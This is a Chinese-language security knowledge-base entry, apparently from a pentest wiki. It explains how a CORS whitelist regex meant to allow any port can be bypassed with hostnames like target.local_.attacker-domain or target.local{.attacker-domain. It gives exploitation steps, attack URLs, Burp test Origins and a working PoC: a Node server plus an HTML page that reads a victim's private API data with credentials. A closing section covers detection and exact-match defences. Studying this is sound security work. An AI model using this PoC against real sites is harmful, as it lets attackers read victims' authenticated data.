---
id: web-generic-cors-special-char-hostname-regex-port-suffix-bypass
title: CORS 正则放行域名后非字母数字后缀 + 浏览器容忍特殊字符主机名：用 victim.com_.attacker.com（多浏览器）或 victim.com{.attacker.com（Safari）通过白名单带凭证读取
type: scenario
domain: web
path: web/generic/cors
technique: cors-regex-port-suffix-special-char-hostname-bypass
tags:
- cors
- misconfiguration
- origin
- hostname-parser
- special-characters
- credentials
- data-exfiltration
- safari
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1429
  verified_at: '2026-12-20T15:14:01+08:00'
  notes: 已对照原文 3.4.6 节与图 05-08 核对：正则字符类允许特殊字符后缀、Burp 实测 Origin https://www.target.local/.example.com 回显 ACAO+ACAC 而 https://www.target.local.example.com 无、NodeJS 承载 serve.js、target.local{ 与 target.local_ 两例均一致；已按原文兼容表修正浏览器接受字符表述（Edge 不接受 -）；无研究者姓名、无 DoS
url: /docs/web/generic/cors/web-generic-cors-special-char-hostname-regex-port-suffix-bypass/
draft: false
kb_aliases:
- CORS 特殊字符主机名
- target.local_.attacker.com
- CORS 端口后缀正则绕过
- 下划线主机名绕过 CORS
- 特殊字符 CORS 绕过
---

## 一句话结论

当 Origin 白名单正则写成 `^https?://(.*\.)?victim\.com([^\.\-a-zA-Z0-9]+.*)?$` 这类「允许子域 + 受信域名后跟任意非字母数字字符开头的后缀（本意是放行任意端口）」的形式时，攻击者利用浏览器对主机名中特殊字符的容忍（`_` 被 Chrome/Edge/Firefox/IE/Safari 全部接受；Safari 还接受 `{`、`}`、`|` 等大量字符；Firefox 还接受 `$`、`+`），用 `http://www.victim.com_.attacker.com/cors-poc` 或 `http://www.victim.com{.attacker.com/cors-poc` 这类主机名加载页面，其 Origin 因带非字母数字后缀被正则判为受信并回显 `Access-Control-Allow-Origin` + `Access-Control-Allow-Credentials: true`，即可带凭证读取数据。

## 原理

- **正则缺陷**：`^https?://(.*\.)?target.local([^\.\-a-zA-Z0-9]+.*)?` 的意图是允许 target.local 及其子域、并放行任意端口；但字符类 `[^\.\-a-zA-Z0-9]` 只排除 `.`、`-`、字母数字，于是 `/`、`_`、`{` 等任意特殊字符开头的后缀都能匹配。
- **原文实测（Burp）**：`Origin: https://www.target.local/.example.com` → 响应回显 `Access-Control-Allow-Origin: https://www.target.local/.example.com`、`Access-Control-Allow-Credentials: true`；而 `Origin: https://www.target.local.example.com`（点紧跟 target.local）→ 响应没有任何 ACAO/ACAC。
- **浏览器对主机名字符的容忍**（原文 2018 年兼容表）：Safari 对表内各行均 YES（`! = $ & ' ( ) * + , ; ^ _ \` { | } ~` 等）；`_` 五者全 YES，`-` 除 Edge 外均为 YES（Chrome/Firefox/IE/Safari）；Firefox 另 YES `$`、`+`。浏览器发出请求前不总校验域名是否合法，「特殊字符可留在主机名里」。
- **攻击构造**：攻击者配泛解析域名指向自己服务器，让页面 URL 主机名为 `www.target.local_.<your-domain>`（靠 `_`，多浏览器可用）或 `target.local{.<your-domain>`（Safari）。页面真实 Origin 字面量含该主机名；服务端正则匹配后回显 ACAO，浏览器只比对 ACAO 是否等于页面自己的真实 Origin，于是放行响应。
- **承载服务**：Apache/Nginx 开箱即用会拒绝带特殊字符主机名的请求，原文用 NodeJS `http.createServer` 写 `serve.js` 承载 `cors.html`（Node 不校验 Host 合法性）。
- **危害**：带 `withCredentials` 的 XHR 读取目标接口 JSON（原文 PoC textarea 显示 id/name/surname/email/account/balance/token）。

## 触发条件

- CORS 白名单正则/校验允许「受信域名后紧跟非字母数字字符开头的后缀」（典型如为支持任意端口写的 `([^\.\-a-zA-Z0-9]+.*)?`）；
- 响应回显 Origin 且 `Access-Control-Allow-Credentials: true`，接口返回敏感数据；
- 攻击者可控一个泛解析域名与服务器（NodeJS），并能用「受信域名字符串 + 特殊字符」拼出主机名；
- 受害者浏览器接受该特殊字符主机名（`_` 全浏览器；`{` 等为 Safari）；
- Cookie 可跨站携带（`SameSite=None; Secure`）或可同站投放。

## 利用步骤

1. 探测 Origin 校验：比较 `Origin: https://www.target.local.example.com`（被拒）与 `https://www.target.local/.example.com`、带 `_`/`{` 后缀的 Origin（看 ACAO/ACAC 是否回显）。
2. 准备泛解析域名指向攻击者服务器；写 NodeJS `serve.js` 与 `cors.html`（`XMLHttpRequest`、`withCredentials=true`，把 `responseText` 写入 textarea）。
3. 启动 Node 服务；用 `http://www.target.local_.<your-domain>/cors-poc`（多浏览器）或 `http://www.target.local{.<your-domain>/cors-poc`（Safari）访问。
4. 页面收到带 ACAO/ACAC 的响应，读出目标接口 JSON 并外带。

## PoC

```js
// serve.js（Node 承载；Apache/Nginx 会拒绝非法 Host）
var http = require('http'), fs = require('fs');
http.createServer(function (req, res) {
  if (req.url == '/cors-poc') {
    res.writeHead(200, {'Content-Type': 'text/html'});
    res.end(fs.readFileSync('cors.html'));
  } else {
    res.writeHead(200, {'Content-Type': 'text/html'});
    res.end('never gonna give you up...');
  }
}).listen(80, '0.0.0.0');
```

```html
<!-- cors.html -->
<body onload="cors()">
<textarea id="container" rows="15" cols="70"></textarea>
<script>
function cors() {
  var req = new XMLHttpRequest();
  req.onload = function () { document.getElementById('container').innerHTML = this.responseText; };
  req.open('GET', 'http://www.target.local/api/private-data', true);
  req.withCredentials = true;
  req.send();
}
</script>
</body>
```

```text
# 访问 URL（<your-domain> 为攻击者泛解析域名）
http://www.target.local_.<your-domain>/cors-poc     # 下划线：Chrome/Edge/Firefox/IE/Safari 均接受
http://www.target.local{.<your-domain>/cors-poc     # 花括号：Safari

# Burp 验证
Origin: https://www.target.local/.example.com   -> ACAO 回显 + ACAC: true
Origin: https://www.target.local.example.com    -> 无 ACAO/ACAC
```

## 变体与关联

- [[web-generic-cors-safari-backtick-hostname-parser-whitelist-bypass]]（Safari 反引号主机名 + 服务端把 Origin 当 URL 解析截断的差异）
- [[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]（子域通配/前置域名通配）
- [[web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass]]（postMessage Origin 正则边界缺陷，同类「正则边界/字符集不严」问题）
- 变体：其他被浏览器容忍的字符与允许任意端口后缀的正则；服务端用精确全串比对则不受影响。

## 检测与防御

- 防御：Origin 用精确白名单全串比对，不要用正则推断端口；必须用正则时端口部分只写 `(:\d+)?$` 并锚定，不接受任意非字母数字后缀；不要回显任意 Origin 到 ACAO。
- 检测：用含 `/`、`_`、`{` 等特殊字符后缀的 Origin 探测 ACAO 是否回显；审计 CORS 正则写法。
